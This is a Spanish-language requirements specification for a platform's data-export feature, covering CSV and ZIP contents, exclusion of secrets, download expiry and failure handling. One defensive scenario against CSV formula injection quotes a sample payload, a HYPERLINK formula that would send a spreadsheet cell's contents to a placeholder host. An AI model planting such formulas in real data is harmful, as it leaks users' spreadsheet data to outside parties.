# plataforma/exportacion-datos Specification

## Purpose

Permite que cada empresa descargue todos sus datos en un formato abierto que se puede leer sin el sistema, para llevarlos a otra herramienta o conservarlos al irse.

## Requirements

### Requirement: Pedido de exportación
Un usuario con el permiso `CONFIGURACION:EXPORTAR_DATOS` SHALL poder pedir la exportación de los datos de su empresa con `POST /api/v1/exportaciones-datos`, que responde 202 con la exportación PENDIENTE y la genera en segundo plano. Una empresa MUST NOT tener más de una exportación PENDIENTE o EN_CURSO; un segundo pedido MUST responder 409 `EXPORTACION_EN_CURSO`. El permiso SHALL incluirse en el rol Administrador.

#### Scenario: Administrador pide la exportación
- **WHEN** el administrador de una empresa ACTIVA pide la exportación de sus datos
- **THEN** el sistema responde 202 con una exportación PENDIENTE a su nombre

#### Scenario: Usuario sin permiso
- **WHEN** un cajero sin el permiso CONFIGURACION:EXPORTAR_DATOS pide la exportación
- **THEN** el sistema responde 403

#### Scenario: Exportación ya en curso
- **WHEN** la empresa pide una exportación mientras otra está EN_CURSO
- **THEN** el sistema responde 409 EXPORTACION_EN_CURSO

### Requirement: Exportación con la empresa sin operar
Una empresa VENCIDA, SUSPENDIDA o DADA_DE_BAJA dentro de su plazo de retiro SHALL poder pedir, consultar y descargar sus exportaciones, aunque el resto de sus escrituras sigan bloqueadas.

#### Scenario: Empresa vencida exporta
- **WHEN** el administrador de una empresa VENCIDA pide la exportación de sus datos
- **THEN** el sistema responde 202 aunque la empresa no pueda registrar ventas

#### Scenario: Empresa dada de baja dentro del plazo
- **WHEN** el administrador de una empresa DADA_DE_BAJA hace 10 días, con 30 días de retiro, descarga su exportación
- **THEN** recibe el archivo

### Requirement: Contenido de la exportación
La exportación SHALL ser un archivo ZIP con un CSV por cada tabla de datos de la empresa, con todas sus filas y con los nombres de columna de la base. También SHALL incluir:
- un `usuarios.csv` con nombre, correo, roles y estado de los usuarios de la empresa;
- una carpeta `archivos/` con las fotos, logos, banners y adjuntos de la empresa;
- un `diccionario.csv` con cada archivo, su tabla y su cantidad de filas;
- un `LEEME.txt` con la empresa, la fecha y la versión de migraciones.

#### Scenario: Productos y ventas en la exportación
- **WHEN** una empresa con 120 productos y 300 ventas descarga su exportación
- **THEN** el ZIP contiene un CSV de productos con 120 filas, un CSV de ventas con 300 filas y el diccionario con esas cantidades

#### Scenario: Usuarios de la empresa
- **WHEN** una empresa con 4 usuarios descarga su exportación
- **THEN** el archivo usuarios.csv tiene 4 filas con sus roles

#### Scenario: Archivos de la empresa
- **WHEN** una empresa con 3 fotos de productos y el logo de su tienda descarga su exportación
- **THEN** la carpeta archivos del ZIP contiene esos 4 archivos

### Requirement: Formato legible de los CSV
Cada CSV SHALL estar en UTF-8 con BOM, separado por comas, con encabezado y comillas cuando hagan falta. Las fechas MUST ir en ISO 8601 y los decimales con punto. Un CSV de una tabla sin filas SHALL incluir solo el encabezado.

#### Scenario: Texto con comas y tildes
- **WHEN** un producto se llama "Azúcar rubia, 1 kg"
- **THEN** su fila en el CSV de productos tiene el nombre entre comillas con la tilde intacta y Excel la abre bien

#### Scenario: Tabla vacía
- **WHEN** la empresa no tiene préstamos
- **THEN** el CSV de préstamos tiene solo el encabezado

### Requirement: Secretos fuera de la exportación
La exportación MUST NOT incluir claves, hashes de claves, tokens, credenciales de canales o pasarelas de pago, ni otros valores cifrados. Las columnas que los guardan SHALL omitirse del CSV de su tabla, y el diccionario SHALL indicar cuáles se omitieron.

#### Scenario: Credenciales de WhatsApp
- **WHEN** una empresa con el canal de WhatsApp conectado descarga su exportación
- **THEN** el CSV de canales no contiene el token de acceso ni ningún valor cifrado, y el diccionario indica la columna omitida

#### Scenario: Usuarios sin claves
- **WHEN** se revisa el archivo usuarios.csv
- **THEN** no contiene la clave ni el hash de la clave de ningún usuario

### Requirement: Consulta y descarga de la exportación
La empresa SHALL poder listar sus exportaciones con `GET /api/v1/exportaciones-datos`, con estado (PENDIENTE, EN_CURSO, LISTA, FALLIDA, VENCIDA), fechas, usuario, tamaño y fecha de vencimiento, y descargar una exportación LISTA con `GET /api/v1/exportaciones-datos/{exportacionId}/archivo`. La exportación SHALL poder descargarse durante 7 días y después eliminarse y quedar VENCIDA. Cada descarga SHALL quedar registrada con el usuario y la fecha.

#### Scenario: Descarga de una exportación lista
- **WHEN** el administrador descarga una exportación LISTA
- **THEN** recibe el ZIP con el nombre `exportacion-<ruc>-<fecha>.zip` y la descarga queda registrada

#### Scenario: Exportación vencida
- **WHEN** se intenta descargar una exportación generada hace 8 días
- **THEN** el sistema responde 410 EXPORTACION_VENCIDA

#### Scenario: Exportación de otra empresa
- **WHEN** un usuario intenta descargar una exportación de otra empresa
- **THEN** el sistema responde 404

### Requirement: Fallo de la exportación
Si la generación falla, la exportación SHALL quedar FALLIDA con un mensaje entendible para la empresa, sin dejar archivos a medias, y la empresa SHALL poder pedir otra. Una exportación EN_CURSO cuando la aplicación se reinicia MUST volver a PENDIENTE y generarse de nuevo.

#### Scenario: Reintento tras un fallo
- **WHEN** una exportación queda FALLIDA y el administrador pide otra
- **THEN** el sistema responde 202 con una exportación nueva

#### Scenario: Reinicio durante la exportación
- **WHEN** la aplicación se reinicia con una exportación EN_CURSO
- **THEN** la exportación vuelve a PENDIENTE y termina LISTA sin intervención

### Requirement: Fórmulas neutralizadas en los CSV
En los CSV de la exportación, una celda de texto que empieza con `=`, `+`, `-`, `@`, tabulación o retorno de carro MUST escribirse con un apóstrofo (`'`) delante, para que la hoja de cálculo la muestre como texto y no la ejecute como fórmula. Las columnas numéricas y de fecha MUST escribirse sin cambios, y los respaldos de la empresa MUST seguir guardando el valor exacto.

#### Scenario: Nombre de cliente con una fórmula
- **WHEN** un visitante de la tienda web registró un pedido con el nombre `=HYPERLINK("https://x/?"&B2,"ver")` y la empresa exporta sus datos
- **THEN** en el CSV de pedidos web el nombre aparece como `'=HYPERLINK("https://x/?"&B2,"ver")`, entre comillas, y la hoja de cálculo lo muestra como texto

#### Scenario: Nombre de usuario con una fórmula
- **WHEN** un usuario de la empresa se llama `@SUM(1+1)` y la empresa exporta sus datos
- **THEN** en `usuarios.csv` su nombre aparece como `'@SUM(1+1)`

#### Scenario: Monto negativo
- **WHEN** un ajuste de inventario tiene la cantidad -5
- **THEN** el CSV de movimientos muestra `-5` sin apóstrofo

#### Scenario: Respaldo de la misma empresa
- **WHEN** se genera un respaldo de la empresa que tiene ese pedido y luego se restaura
- **THEN** el nombre del cliente queda restaurado sin el apóstrofo, igual que antes del respaldo
